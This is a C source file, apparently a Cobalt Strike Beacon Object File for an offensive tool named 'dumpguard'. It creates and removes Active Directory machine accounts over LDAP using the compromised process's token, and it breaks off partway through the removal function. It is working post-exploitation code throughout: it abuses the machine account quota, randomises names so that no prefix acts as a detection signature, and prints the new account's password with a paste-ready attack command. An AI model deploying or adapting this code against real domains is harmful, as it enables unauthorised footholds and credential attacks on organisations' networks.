//dgb_addcomputer.c - create a machine account via LDAP using the current token
//qol mode for the dumpguard spn-account requirement: replaces the
//socks-proxied impacket/bloodyad addcomputer step.
//add shape matches bloodyAD/impacket's proven ldap sequence: objectClass
//chain, sAMAccountName, dNSHostName, userAccountControl=4096 (enabled),
//explicit default SPNs; unicodePwd set via a follow-up modify.


#include "beacon.h"
#include "dgb_addcomputer.h"
#include "dgb_api.h"


//wide string helpers (distinct names - single translation unit)

static void ac_wcopy(wchar_t* dst, const wchar_t* src, uint32_t cap)
{
    if (!dst || !cap) return;
    if (!src) { dst[0] = 0; return; }
    uint32_t i;
    for (i = 0; i < cap - 1 && src[i]; i++) dst[i] = src[i];
    dst[i] = 0;
}

static void ac_wcat(wchar_t* dst, uint32_t cap, const wchar_t* src)
{
    if (!dst || !cap || !src) return;
    uint32_t len = 0;
    while (len < cap && dst[len]) len++;
    uint32_t i = 0;
    while (len < cap - 1 && src[i]) dst[len++] = src[i++];
    dst[len] = 0;
}

static uint32_t ac_wlen(const wchar_t* s)
{
    uint32_t n = 0;
    while (s && s[n]) n++;
    return n;
}


//default domain from the current token: GetUserNameExW(NameDnsDomain)
//returns "DNS.DOMAIN\user" - take the part before the backslash

static BOOL ac_default_domain(wchar_t* domainOut, uint32_t cap)
{
    if (domainOut && cap) domainOut[0] = 0;
    if (!g_api.pGetUserNameExW) return FALSE;

    wchar_t buf[256];
    MSVCRT$memset(buf, 0, sizeof(buf));
    ULONG len = 256;
    if (!g_api.pGetUserNameExW(NameDnsDomain, buf, &len)) return FALSE;

    uint32_t i;
    for (i = 0; buf[i] && buf[i] != L'\\' && i < cap - 1; i++) {
        domainOut[i] = buf[i];
    }
    domainOut[i] = 0;
    return domainOut[0] != 0;
}


//random machine name: 11 random uppercase alphanumerics (within the
//15-char netbios limit; no fixed prefix - a prefix would be a signature)

static BOOL ac_gen_name(wchar_t* nameOut, uint32_t cap)
{
    static const char charset[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    uint8_t rnd[11];
    if (!DgbGenRandom(rnd, sizeof(rnd))) return FALSE;

    uint32_t pos = 0;
    for (uint32_t i = 0; i < 11 && pos < cap - 1; i++) {
        nameOut[pos++] = (wchar_t)charset[rnd[i] % 36];
    }
    nameOut[pos] = 0;
    return TRUE;
}


//random 24-char alphanumeric password with guaranteed upper/lower/digit
//(meets default AD complexity; alnum-only so it pastes cleanly into cmdlines)

static BOOL ac_gen_password(char* pwdOut, uint32_t cap)
{
    static const char upper[] = "ABCDEFGHJKMNPQRSTUVWXYZ";
    static const char lower[] = "abcdefghjkmnpqrstuvwxyz";
    static const char digit[] = "23456789";
    static const char all[] =
        "ABCDEFGHJKMNPQRSTUVWXYZabcdefghjkmnpqrstuvwxyz23456789";

    uint8_t rnd[24];
    if (!DgbGenRandom(rnd, sizeof(rnd))) return FALSE;

    if (cap < 25) return FALSE;
    pwdOut[0] = upper[rnd[0] % (sizeof(upper) - 1)];
    pwdOut[1] = lower[rnd[1] % (sizeof(lower) - 1)];
    pwdOut[2] = digit[rnd[2] % (sizeof(digit) - 1)];
    for (uint32_t i = 3; i < 24; i++) {
        pwdOut[i] = all[rnd[i] % (sizeof(all) - 1)];
    }
    pwdOut[24] = 0;
    return TRUE;
}


//one-line explanation for common ldap result codes

static const char* ldap_rc_explain(ULONG rc)
{
    switch (rc) {
    case 0:  return "success";
    case 19: return "constraint violation (password likely violates domain policy)";
    case 32: return "no such object (DN or domain wrong?)";
    case 49: return "invalid credentials (this process needs a domain user token)";
    case 50: return "insufficient access rights (not permitted to create machine accounts)";
    case 53: return "unwilling to perform (machine account quota exhausted, or password rules)";
    case 68: return "entry already exists (choose a different name)";
    case 80: return "unrecognised ldap error";
    case 81: return "cannot reach the DC (down, firewalled, or DNS/DC-locator failure)";
    case 82: return "local error (usually SSPI/SASL - see the detail string)";
    case 89: return "parameter error (an argument was rejected client-side)";
    default: return NULL;
    }
}

//wide substring search

static BOOL ac_wcontains(const wchar_t* hay, const wchar_t* needle)
{
    if (!hay || !needle || !needle[0]) return FALSE;
    for (uint32_t h = 0; hay[h]; h++) {
        uint32_t i = 0;
        while (needle[i] && hay[h + i] == needle[i]) i++;
        if (!needle[i]) return TRUE;
    }
    return FALSE;
}

//hex one-liners for win32 codes that ride in serverExtErr.
//only sourced mappings (winerror.h): 0x52D ERROR_PASSWORD_RESTRICTION,
//0x52E ERROR_LOGON_FAILURE, 0x775 ERROR_ACCOUNT_LOCKED_OUT

static const char* win32_ext_explain(ULONG code)
{
    switch (code) {
    case 0x52D: return "password violates domain policy (ERROR_PASSWORD_RESTRICTION)";
    case 0x52E: return "logon failed / bad credentials (ERROR_LOGON_FAILURE)";
    case 0x775: return "account is locked out (ERROR_ACCOUNT_LOCKED_OUT)";
    default: return NULL;
    }
}

//LDAP_OPT_SERVER_EXT_ERROR is missing from older mingw winldap.h
#ifndef LDAP_OPT_SERVER_EXT_ERROR
#define LDAP_OPT_SERVER_EXT_ERROR 0x34
#endif

static void ldap_fail(const char* what, ULONG rc, LDAP* ld)
{
    //extended detail. per MS docs the returned error strings are owned by
    //the ldap runtime - do NOT free them
    wchar_t ext[256];
    wchar_t srvErr[256];
    ext[0] = 0;
    srvErr[0] = 0;
    ULONG srvExtErr = 0;
    ULONG errNum = 0;

    if (ld && g_api.pLdapGetOption) {
        PWCHAR es = NULL;
        if (g_api.pLdapGetOption(ld, LDAP_OPT_ERROR_STRING, &es) == LDAP_SUCCESS &&
            es && es[0]) {
            ac_wcopy(ext, es, 256);
        }
        es = NULL;
        if (g_api.pLdapGetOption(ld, LDAP_OPT_SERVER_ERROR, &es) == LDAP_SUCCESS &&
            es && es[0]) {
            ac_wcopy(srvErr, es, 256);
        }
        g_api.pLdapGetOption(ld, LDAP_OPT_SERVER_EXT_ERROR, &srvExtErr);
        g_api.pLdapGetOption(ld, LDAP_OPT_ERROR_NUMBER, &errNum);
    }

    ULONG lastErr = g_api.pLdapGetLastError ? g_api.pLdapGetLastError() : rc;
    const char* ex = ldap_rc_explain(rc);

    BeaconPrintf(CALLBACK_ERROR, "[DGB] LDAP: %s unsuccessful: ldap=%lu (%s)",
        what, rc, ex ? ex : "?");
    if (ext[0] || srvErr[0] || srvExtErr || (errNum && errNum != rc) || (lastErr && lastErr != rc)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] LDAP:   detail: ext='%ls' server-error='%ls' server-ext-error=0x%lx err-num=%lu last-error=%lu",
            ext, srvErr, srvExtErr, errNum, lastErr);
    }

    const char* w32ex = win32_ext_explain(srvExtErr);
    if (w32ex) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] LDAP:   => %s", w32ex);
    }
    //impacket convention: quota-exceeded surfaces as status 216D in the
    //error string (not a winerror.h code) - match it there
    if (rc == 53 && (ac_wcontains(ext, L"216D") || ac_wcontains(srvErr, L"216D") ||
                     ac_wcontains(ext, L"216d") || ac_wcontains(srvErr, L"216d"))) {
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] LDAP:   => machine account quota exhausted (status 216D in the error string)");
    }
}


//resolve the actual DC hostname for the domain via the DC locator.
//(GSS-SPNEGO needs ldap/<dc-hostname> tickets - the domain FQDN has no
//such SPN and yields LDAP_LOCAL_ERROR at bind time)

static BOOL ac_resolve_dc(const wchar_t* domain, wchar_t* hostOut, uint32_t cap)
{
    if (hostOut && cap) hostOut[0] = 0;
    if (!g_api.pDsGetDcName || !g_api.pNetApiBufferFree) return FALSE;

    PDOMAIN_CONTROLLER_INFOW info = NULL;
    DWORD rc = g_api.pDsGetDcName(NULL, (LPCWSTR)domain, NULL, NULL,
        DS_DIRECTORY_SERVICE_REQUIRED | DS_RETURN_DNS_NAME, &info);
    if (rc != 0 || !info) {
        DGB_DBG("[DGB] addcomputer: DsGetDcNameW(%ls) returned err=%u", domain, (unsigned)rc);
        return FALSE;
    }

    const wchar_t* p = info->DomainControllerName;
    while (*p == L'\\' || *p == L'/') p++;  //strip leading backslashes
    ac_wcopy(hostOut, p, cap);
    g_api.pNetApiBufferFree(info);

    return hostOut[0] != 0;
}


//build "DC=a,DC=b" from "a.b"

static void ac_domain_dn(const wchar_t* domain, wchar_t* dnOut, uint32_t cap)
{
    dnOut[0] = 0;
    const wchar_t* p = domain;
    while (*p) {
        const wchar_t* dot = p;
        while (*dot && *dot != L'.') dot++;
        ac_wcat(dnOut, cap, L"DC=");
        while (p < dot) {
            uint32_t len = ac_wlen(dnOut);
            if (len >= cap - 1) return;
            dnOut[len] = *p++;
            dnOut[len + 1] = 0;
        }
        if (*dot == L'.') {
            ac_wcat(dnOut, cap, L",");
            p = dot + 1;
        }
    }
}


//connect + bind helper. plain=FALSE uses LDAPS/636, plain=TRUE uses
//ldap_initW on 389 with LDAP_OPT_SIGN/ENCRYPT requested (GSS-SPNEGO SASL
//gives signing+sealing, which AD accepts for unicodePwd sets).
//returns an ldap result code; *ldOut is set on LDAP_SUCCESS.

static ULONG ac_connect_bind(LDAP** ldOut, const wchar_t* host, BOOL plain)
{
    *ldOut = NULL;

    LDAP* ld = plain ? g_api.pLdapInit((PWCHAR)host, 389)
                     : g_api.pLdapSslInit((PWCHAR)host, 636, 1);
    DGB_DBG("[DGB] addcomputer: %s(%ls) => %p", plain ? "ldap_initW" : "ldap_sslinitW", host, ld);
    if (!ld) return 81;  //LDAP_SERVER_DOWN

    ULONG ver = 3;
    ULONG rc = g_api.pLdapSetOption(ld, LDAP_OPT_PROTOCOL_VERSION, &ver);
    DGB_DBG("[DGB] addcomputer: ldap_set_option(PROTOCOL_VERSION=3) => rc=%lu", rc);
    if (rc != LDAP_SUCCESS) {
        g_api.pLdapUnbind(ld);
        return rc;
    }

    if (plain) {
        //per MS docs these belong to LDAP_AUTH_NEGOTIATE binds (kerberos
        //signing/sealing); they are ULONG values via pointer
        ULONG on = 1;
        ULONG rcSign = g_api.pLdapSetOption(ld, LDAP_OPT_SIGN, &on);
        ULONG rcEnc = g_api.pLdapSetOption(ld, LDAP_OPT_ENCRYPT, &on);
        DGB_DBG("[DGB] addcomputer: LDAP_OPT_SIGN => rc=%lu, LDAP_OPT_ENCRYPT => rc=%lu", rcSign, rcEnc);
        (void)rcSign;
        (void)rcEnc;
    }

    //primary bind: negotiate with current credentials - the standard wldap32
    //pattern; negotiates kerberos/ntlm plus signing/sealing automatically
    rc = g_api.pLdapBindS(ld, NULL, NULL, LDAP_AUTH_NEGOTIATE);
    DGB_DBG("[DGB] addcomputer: ldap_bind_s(NEGOTIATE) => rc=%lu", rc);

    if (rc != LDAP_SUCCESS && g_api.pLdapSaslBindS) {
        //fallback: explicit SASL GSS-SPNEGO. NOTE: wldap32 rejects NULL
        //dn/cred for SASL binds with LDAP_PARAM_ERROR (SDK marks DistName
        //_In_; wine's wldap32 validates !dn || !cred the same) - empty dn +
        //empty berval = current thread credentials
        BERVAL cred;
        cred.bv_len = 0;
        cred.bv_val = NULL;
        rc = (ULONG)g_api.pLdapSaslBindS(ld, (PWCHAR)L"", (PWCHAR)L"GSS-SPNEGO", &cred, NULL, NULL, NULL);
        DGB_DBG("[DGB] addcomputer: ldap_sasl_bind_s(GSS-SPNEGO) => rc=%lu", rc);
    }

    if (rc != LDAP_SUCCESS) {
        g_api.pLdapUnbind(ld);
        return rc;
    }

    *ldOut = ld;
    return LDAP_SUCCESS;
}


//machine name validation: 1-15 chars + optional trailing $ (stripped by
//caller); letters/digits/hyphen/underscore only - this rejects whitespace
//and any other junk (malformed args should fail before any ldap traffic)

static BOOL ac_name_valid(const wchar_t* nameIn)
{
    uint32_t len = ac_wlen(nameIn);
    if (len && nameIn[len - 1] == L'$') len--;  //trailing $ doesn't count
    if (len == 0 || len > 15) return FALSE;
    for (uint32_t i = 0; i < len; i++) {
        wchar_t c = nameIn[i];
        if (!((c >= L'A' && c <= L'Z') || (c >= L'a' && c <= L'z') ||
              (c >= L'0' && c <= L'9') || c == L'-' || c == L'_')) {
            return FALSE;
        }
    }
    return TRUE;
}


//structural dump of an ldap add/modify request - shows the exact wire
//shape (attribute names, value types, lengths) without printing secrets.
//unicodePwd shows only length + first/last bytes (should read
//len=52 first=22 last2=2200 for a 24-char quoted UTF-16LE password)

static void ac_dump_request(const wchar_t* dn, LDAPModW* mods[], BOOL asError)
{
#ifndef DGB_PROD
    int cb = asError ? CALLBACK_ERROR : CALLBACK_OUTPUT;
    BeaconPrintf(cb, "[DGB] addcomputer: request contents: dn=%ls", dn);
    for (uint32_t i = 0; mods[i]; i++) {
        LDAPModW* m = mods[i];
        BOOL isBv = (m->mod_op & LDAP_MOD_BVALUES) != 0;
        ULONG op = m->mod_op & 0x7F;
        const char* opStr = op == LDAP_MOD_ADD ? "add" :
                            op == LDAP_MOD_REPLACE ? "replace" : "delete";
        if (isBv) {
            PBERVAL* bv = m->mod_vals.modv_bvals;
            uint32_t count = 0;
            while (bv && bv[count]) count++;
            BeaconPrintf(cb, "[DGB]   attr[%u] %ls op=%s berval values=%u",
                i, m->mod_type, opStr, count);
            for (uint32_t v = 0; v < count; v++) {
                PBERVAL b = bv[v];
                if (b && b->bv_val && b->bv_len >= 4) {
                    BeaconPrintf(cb, "[DGB]     val[%u] len=%lu first=%02x last2=%02x%02x",
                        v, (ULONG)b->bv_len,
                        (uint8_t)b->bv_val[0],
                        (uint8_t)b->bv_val[b->bv_len - 2],
                        (uint8_t)b->bv_val[b->bv_len - 1]);
                } else {
                    BeaconPrintf(cb, "[DGB]     val[%u] len=%lu (null or short buffer)",
                        v, b ? (ULONG)b->bv_len : 0);
                }
            }
        } else {
            PWCHAR* sv = m->mod_vals.modv_strvals;
            uint32_t count = 0;
            while (sv && sv[count]) count++;
            BeaconPrintf(cb, "[DGB]   attr[%u] %ls op=%s string values=%u",
                i, m->mod_type, opStr, count);
            for (uint32_t v = 0; v < count; v++) {
                BeaconPrintf(cb, "[DGB]     val[%u] strlen=%u", v, ac_wlen(sv[v]));
            }
        }
    }
#else
    (void)dn; (void)mods; (void)asError;
#endif
}


//addcomputer entry point

BOOL DgbAddComputerRun(const wchar_t* nameIn, const wchar_t* domainIn, const wchar_t* dcIn, BOOL preferPlainLdap)
{
    //wldap32 must be resolved
    if (!g_api.pLdapSslInit || !g_api.pLdapInit || !g_api.pLdapSetOption ||
        !g_api.pLdapSaslBindS || !g_api.pLdapAddS || !g_api.pLdapModifyS ||
        !g_api.pLdapDeleteS || !g_api.pLdapUnbind) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] addcomputer: could not resolve the wldap32 exports");
        return FALSE;
    }

    //domain: explicit arg, else current token's DNS domain
    wchar_t domain[256];
    if (domainIn && *domainIn) {
        ac_wcopy(domain, domainIn, 256);
    } else if (!ac_default_domain(domain, 256)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] addcomputer: cannot determine the current domain - supply it explicitly");
        return FALSE;
    }

    //name: explicit arg (validated; trailing $ stripped), else generated
    wchar_t name[16];
    if (nameIn && *nameIn) {
        if (!ac_name_valid(nameIn)) {
            BeaconPrintf(CALLBACK_ERROR,
                "[DGB] addcomputer: machine name '%ls' is invalid (1-15 chars, letters/digits/-/_, no spaces)",
                nameIn);
            return FALSE;
        }
        ac_wcopy(name, nameIn, 16);
        uint32_t n = ac_wlen(name);
        if (n > 0 && name[n - 1] == L'$') name[n - 1] = 0;
    } else {
        if (!ac_gen_name(name, 16)) {
            BeaconPrintf(CALLBACK_ERROR, "[DGB] addcomputer: could not generate the machine name (RNG)");
            return FALSE;
        }
    }

    char pwd[25];
    if (!ac_gen_password(pwd, sizeof(pwd))) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] addcomputer: could not generate the password (RNG)");
        return FALSE;
    }

    //derived strings
    wchar_t baseDn[256];
    ac_domain_dn(domain, baseDn, 256);
    if (!baseDn[0]) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] addcomputer: domain '%ls' is not valid", domain);
        return FALSE;
    }

    wchar_t dn[320];
    dn[0] = 0;
    ac_wcat(dn, 320, L"CN=");
    ac_wcat(dn, 320, name);
    ac_wcat(dn, 320, L",CN=Computers,");
    ac_wcat(dn, 320, baseDn);

    wchar_t samName[24];
    samName[0] = 0;
    ac_wcat(samName, 24, name);
    ac_wcat(samName, 24, L"$");

    wchar_t dnsHost[320];
    dnsHost[0] = 0;
    ac_wcat(dnsHost, 320, name);
    ac_wcat(dnsHost, 320, L".");
    ac_wcat(dnsHost, 320, domain);

    //default computer SPNs (heap scratch to keep the stack frame small).
    //both reference implementations - bloodyAD and impacket - write them
    //explicitly in the add rather than relying on dNSHostName auto-derivation
    wchar_t* spnScratch = (wchar_t*)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT,
        4 * 344 * sizeof(wchar_t));
    wchar_t* spnHost     = spnScratch;
    wchar_t* spnHostFqdn = spnScratch ? spnScratch + 344 : NULL;
    wchar_t* spnRkh      = spnScratch ? spnScratch + 2 * 344 : NULL;
    wchar_t* spnRkhFqdn  = spnScratch ? spnScratch + 3 * 344 : NULL;
    if (spnScratch) {
        ac_wcat(spnHost, 344, L"HOST/");             ac_wcat(spnHost, 344, name);
        ac_wcat(spnHostFqdn, 344, L"HOST/");         ac_wcat(spnHostFqdn, 344, dnsHost);
        ac_wcat(spnRkh, 344, L"RestrictedKrbHost/"); ac_wcat(spnRkh, 344, name);
        ac_wcat(spnRkhFqdn, 344, L"RestrictedKrbHost/"); ac_wcat(spnRkhFqdn, 344, dnsHost);
    }

    //unicodePwd: UTF-16LE of the quoted password (no trailing NUL)
    wchar_t pwdQuoted[32];
    pwdQuoted[0] = L'"';
    uint32_t n = 0;
    for (n = 0; pwd[n] && n < 28; n++) pwdQuoted[1 + n] = (wchar_t)pwd[n];
    pwdQuoted[1 + n] = L'"';
    pwdQuoted[2 + n] = 0;
    uint32_t pqLen = n + 2;

    BERVAL pwdVal;
    pwdVal.bv_len = pqLen * sizeof(wchar_t);
    pwdVal.bv_val = (PCHAR)pwdQuoted;
    BERVAL* pwdVals[] = { &pwdVal, NULL };

    //resolve the target DC. precedence: dc: override > DsGetDcName > domain
    //FQDN. the FQDN alone fails the bind (ldap=82): there is no ldap/<fqdn>
    //SPN for GSS-SPNEGO to request a ticket for - DCs register ldap/<hostname>
    wchar_t target[256];
    if (dcIn && *dcIn) {
        ac_wcopy(target, dcIn, 256);
        DGB_DBG("[DGB] addcomputer: targeting DC from dc: override => %ls", target);
    } else if (!ac_resolve_dc(domain, target, 256)) {
        ac_wcopy(target, domain, 256);
        DGB_DBG("[DGB] addcomputer: DC locator unsuccessful - using the domain FQDN %ls", target);
    }

    //connect + bind with the caller's token. default LDAPS/636; the 'ldap'
    //keyword or a server-down (81) result falls back to plain LDAP/389 with
    //SASL signing+sealing (accepted by AD for unicodePwd - not cleartext)
    BOOL plain = preferPlainLdap;

    BeaconPrintf(CALLBACK_OUTPUT, "[DGB] addcomputer: target DC: %s://%ls:%u",
        plain ? "ldap" : "ldaps", target, plain ? 389u : 636u);

    LDAP* ld = NULL;
    ULONG rc = ac_connect_bind(&ld, target, plain);

    if (rc == 81 && !plain) {
        DGB_DBG("[DGB] addcomputer: LDAPS reports server-down (81) - retrying over plain LDAP/389");
        BeaconPrintf(CALLBACK_OUTPUT,
            "[DGB] addcomputer: cannot reach ldaps://%ls:636 - retrying ldap://%ls:389", target, target);
        plain = TRUE;
        rc = ac_connect_bind(&ld, target, plain);
    }

    if (rc != LDAP_SUCCESS) {
        ldap_fail(plain ? "ldap connect/bind over 389" : "ldaps connect/bind over 636", rc, ld);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DGB] addcomputer: using transport: %s",
        plain ? "LDAP with SASL seal (389)" : "LDAPS (636)");

    //single add matching bloodyAD/impacket's proven shape: DCs refuse
    //machine-account adds without an initial password - 53/5003
    //WILL_NOT_PERFORM for UAC 4096 AND 4098 alike when unicodePwd is absent;
    //both reference tools put unicodePwd IN the add.
    //  step 1: add object, enabled, with default SPNs and unicodePwd
    //  step 2: defensive re-enable (replace 4096) - idempotent no-op if the
    //          DC stored it enabled
    //each failure is reported by step name with the extended error detail
    PWCHAR ocVals[] = {
        (PWCHAR)L"top", (PWCHAR)L"person", (PWCHAR)L"organizationalPerson",
        (PWCHAR)L"user", (PWCHAR)L"computer", NULL
    };
    PWCHAR samVals[] = { samName, NULL };
    PWCHAR uacValsAdd[] = { (PWCHAR)L"4096", NULL };
    PWCHAR dnsVals[] = { dnsHost, NULL };

    LDAPModW addMods[6];
    MSVCRT$memset(addMods, 0, sizeof(addMods));
    addMods[0].mod_op = LDAP_MOD_ADD;
    addMods[0].mod_type = (PWCHAR)L"objectClass";
    addMods[0].mod_vals.modv_strvals = ocVals;
    addMods[1].mod_op = LDAP_MOD_ADD;
    addMods[1].mod_type = (PWCHAR)L"sAMAccountName";
    addMods[1].mod_vals.modv_strvals = samVals;
    addMods[2].mod_op = LDAP_MOD_ADD;
    addMods[2].mod_type = (PWCHAR)L"dNSHostName";
    addMods[2].mod_vals.modv_strvals = dnsVals;
    addMods[3].mod_op = LDAP_MOD_ADD;
    addMods[3].mod_type = (PWCHAR)L"userAccountControl";
    addMods[3].mod_vals.modv_strvals = uacValsAdd;

    //SPN attribute only if the scratch alloc succeeded
    PWCHAR spnVals[] = { spnHost, spnHostFqdn, spnRkh, spnRkhFqdn, NULL };
    addMods[4].mod_op = LDAP_MOD_ADD;
    addMods[4].mod_type = (PWCHAR)L"servicePrincipalName";
    addMods[4].mod_vals.modv_strvals = spnVals;

    //unicodePwd in the add: value = "password" incl. quotes, UTF-16LE,
    //bv_len = byte count, no NUL terminator, BERVAL with MOD_BVALUES
    addMods[5].mod_op = LDAP_MOD_ADD | LDAP_MOD_BVALUES;
    addMods[5].mod_type = (PWCHAR)L"unicodePwd";
    addMods[5].mod_vals.modv_bvals = pwdVals;

    LDAPModW* addArr[] = {
        &addMods[0], &addMods[1], &addMods[2], &addMods[3], NULL, NULL, NULL, NULL
    };
    addArr[5] = &addMods[5];
    if (spnScratch) addArr[4] = &addMods[4];

    //step 1: add the object (enabled, default SPNs, initial password)
    DGB_DBG("[DGB] addcomputer: step 1 ldap_add_s dn=%ls - attributes: objectClass sAMAccountName dNSHostName userAccountControl(4096) servicePrincipalName(%s) unicodePwd(ADD, <redacted>)", dn, spnScratch ? "4" : "0");
    if (g_dgbVerbose) ac_dump_request(dn, addArr, FALSE);
    rc = g_api.pLdapAddS(ld, dn, addArr);
    DGB_DBG("[DGB] addcomputer: step 1 => rc=%lu", rc);
    if (rc != LDAP_SUCCESS) {
        ac_dump_request(dn, addArr, TRUE);  //wire shape at failure - no secrets
        if (spnScratch) LocalFree(spnScratch);
        ldap_fail("step 1 (object add)", rc, ld);
        g_api.pLdapUnbind(ld);
        return FALSE;
    }
    if (spnScratch) {
        LocalFree(spnScratch);
        spnScratch = NULL;
    }

    //step 2: defensive re-enable - idempotent replace to 4096. covers DCs
    //that silently store the account disabled despite the add requesting
    //enabled; a no-op otherwise
    PWCHAR uacValsEn[] = { (PWCHAR)L"4096", NULL };  //WORKSTATION_TRUST_ACCOUNT, enabled
    LDAPModW uacMod;
    MSVCRT$memset(&uacMod, 0, sizeof(uacMod));
    uacMod.mod_op = LDAP_MOD_REPLACE;
    uacMod.mod_type = (PWCHAR)L"userAccountControl";
    uacMod.mod_vals.modv_strvals = uacValsEn;
    LDAPModW* uacArr[] = { &uacMod, NULL };

    DGB_DBG("[DGB] addcomputer: step 2 ldap_modify_s dn=%ls - attributes: userAccountControl(REPLACE 4096, idempotent re-enable)", dn);
    rc = g_api.pLdapModifyS(ld, dn, uacArr);
    DGB_DBG("[DGB] addcomputer: step 2 => rc=%lu", rc);
    if (rc != LDAP_SUCCESS) {
        ldap_fail("step 2 (account re-enable)", rc, ld);
        if (g_api.pLdapDeleteS) {
            ULONG drc = g_api.pLdapDeleteS(ld, dn);
            if (drc == LDAP_SUCCESS) {
                BeaconPrintf(CALLBACK_ERROR, "[DGB] addcomputer: rollback complete - removed %ls", dn);
            } else {
                ldap_fail("rollback ldap_delete_s", drc, ld);
            }
        }
        g_api.pLdapUnbind(ld);
        return FALSE;
    }

    g_api.pLdapUnbind(ld);

    //results - always visible, coalesced into one chunk
    //(CS shows each BeaconPrintf as a separate "received output" block).
    //heap buffer to keep the stack frame under the 4K chkstk threshold
    char* block = (char*)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT, 2048);
    if (!block) {
        //fall back to per-line prints
        BeaconPrintf(CALLBACK_OUTPUT, "[DGB] machine account created: %ls / %ls / password=%s", samName, domain, pwd);
        return TRUE;
    }
    int blen = 0;
    int w;
    //_snprintf returns -1 on truncation; only advance on success so a
    //truncated field can never push blen negative (OOB write on the next call)
    w = MSVCRT$_snprintf(block + blen, 2048 - blen,
        "[DGB] machine account created:\n");
    if (w > 0) blen += w;
    w = MSVCRT$_snprintf(block + blen, 2048 - blen,
        "[DGB]   name      %ls\n", samName);
    if (w > 0) blen += w;
    w = MSVCRT$_snprintf(block + blen, 2048 - blen,
        "[DGB]   password  %s\n", pwd);
    if (w > 0) blen += w;
    w = MSVCRT$_snprintf(block + blen, 2048 - blen,
        "[DGB]   domain    %ls\n", domain);
    if (w > 0) blen += w;
    w = MSVCRT$_snprintf(block + blen, 2048 - blen,
        "[DGB]   dn        %ls\n", dn);
    if (w > 0) blen += w;
    w = MSVCRT$_snprintf(block + blen, 2048 - blen,
        "[DGB] paste-ready dumpguard command:\n");
    if (w > 0) blen += w;
    w = MSVCRT$_snprintf(block + blen, 2048 - blen,
        "[DGB]   dumpguard %ls %ls %s host/%ls\n",
        domain, samName, pwd, dnsHost);
    if (w > 0) blen += w;
    if (blen >= 2048) blen = 0;  //should not happen (buffer sized generously)
    block[blen] = 0;
    BeaconPrintf(CALLBACK_OUTPUT, "%s", block);
    LocalFree(block);

    return TRUE;
}


// ============================================================
//removecomputer - delete a machine account we created.
//mirrors addcomputer's bind path exactly (dc: override > DsGetDcName >
//domain FQDN, LDAPS/636 with plain-LDAP/389+SASL fallback on rc 81)
// ============================================================

#ifndef LDAP_SCOPE_SUBTREE
#define LDAP_SCOPE_SUBTREE 2
#endif

//print one multi-valued attribute, one line per value (empty = skipped)

static void ac_print_attr_multi(LDAP* ld, LDAPMessage* entry, const wchar_t* attr, const char* label)
{
    PWCHAR* vals = g_api.pLdapGetValues(ld, entry, (PWCHAR)attr);
    if (!vals) return;
    for (uint32_t i = 0; vals[i]; i++) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DGB]   %-11s %ls", label, vals[i]);
    }
    g_api.pLdapValueFree(vals);
}

BOOL DgbRemoveComputerRun(const wchar_t* nameIn, const wchar_t* domainIn, const wchar_t* dcIn, BOOL preferPlainLdap)
{
    if (!g_api.pLdapSslInit || !g_api.pLdapInit || !g_api.pLdapSetOption ||
        !g_api.pLdapSaslBindS || !g_api.pLdapDeleteS || !g_api.pLdapUnbind ||
        !g_api.pLdapSearchS || !g_api.pLdapFirstEntry || !g_api.pLdapNextEntry ||
        !g_api.pLdapCountEntries || !g_api.pLdapGetDn || !g_api.pLdapGetValues ||
        !g_api.pLdapValueFree || !g_api.pLdapMsgfree) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] removecomputer: could not resolve the wldap32 exports");
        return FALSE;
    }

    //name is required (with or without trailing $); domain optional
    if (!nameIn || !*nameIn) {
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] removecomputer: a machine name is required - dumpguard-removecomputer <name> [domain]");
        return FALSE;
    }
    if (!ac_name_valid(nameIn)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] removecomputer: machine name '%ls' is invalid (1-15 chars, letters/digits/-/_, no spaces)",
            nameIn);
        return FALSE;
    }
    wchar_t name[16];
    ac_wcopy(name, nameIn, 16);
    uint32_t nl = ac_wlen(name);
    if (nl > 0 && name[nl - 1] == L'$') name[nl - 1] = 0;

    wchar_t domain[256];
    if (domainIn && *domainIn) {
        ac_wcopy(domain, domainIn, 256);
    } else if (!ac_default_domain(domain, 256)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] removecomputer: cannot determine the current domain - supply it explicitly");
        return FALSE;
    }

    wchar_t baseDn[256];
    ac_domain_dn(domain, baseDn, 256);
    if (!baseDn[0]) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] removecomputer: domain '%ls' is not valid", domain);
        return FALSE;
    }

    wchar_t samName[24];
    samName[0] = 0;
    ac_wcat(samName, 24, name);
    ac_wcat(samName, 24, L"$");

    //target DC: same precedence as addcomputer
    wchar_t target[256];
    if (dcIn && *dcIn) {
        ac_wcopy(target, dcIn, 256);
        DGB_DBG("[DGB] removecomputer: targeting DC from dc: override => %ls", target);
    } else if (!ac_resolve_dc(domain, target, 256)) {
        ac_wcopy(target, domain, 256);
        DGB_DBG("[DGB] removecomputer: DC locator unsuccessful - using the domain FQDN %ls", target);
    }

    BOOL plain = preferPlainLdap;

    BeaconPrintf(CALLBACK_OUTPUT, "[DGB] removecomputer: target DC: %s://%ls:%u",
        plain ? "ldap" : "ldaps", target, plain ? 389u : 636u);

    LDAP* ld = NULL;
    ULONG rc = ac_connect_bind(&ld, target, plain);
    if (rc == 81 && !plain) {
        DGB_DBG("[DGB] removecomputer: LDAPS reports server-down (81) - retrying over plain LDAP/389");
        BeaconPrintf(CALLBACK_OUTPUT,
            "[DGB] removecomputer: cannot reach ldaps://%ls:636 - retrying ldap://%ls:389", target, target);
        plain = TRUE;
        rc = ac_connect_bind(&ld, target, plain);
    }
    if (rc != LDAP_SUCCESS) {
        ldap_fail(plain ? "ldap connect/bind over 389" : "ldaps connect/bind over 636", rc, ld);
        return FALSE;
    }

    //resolve the computer object by sAMAccountName
    wchar_t filter[80];
    filter[0] = 0;
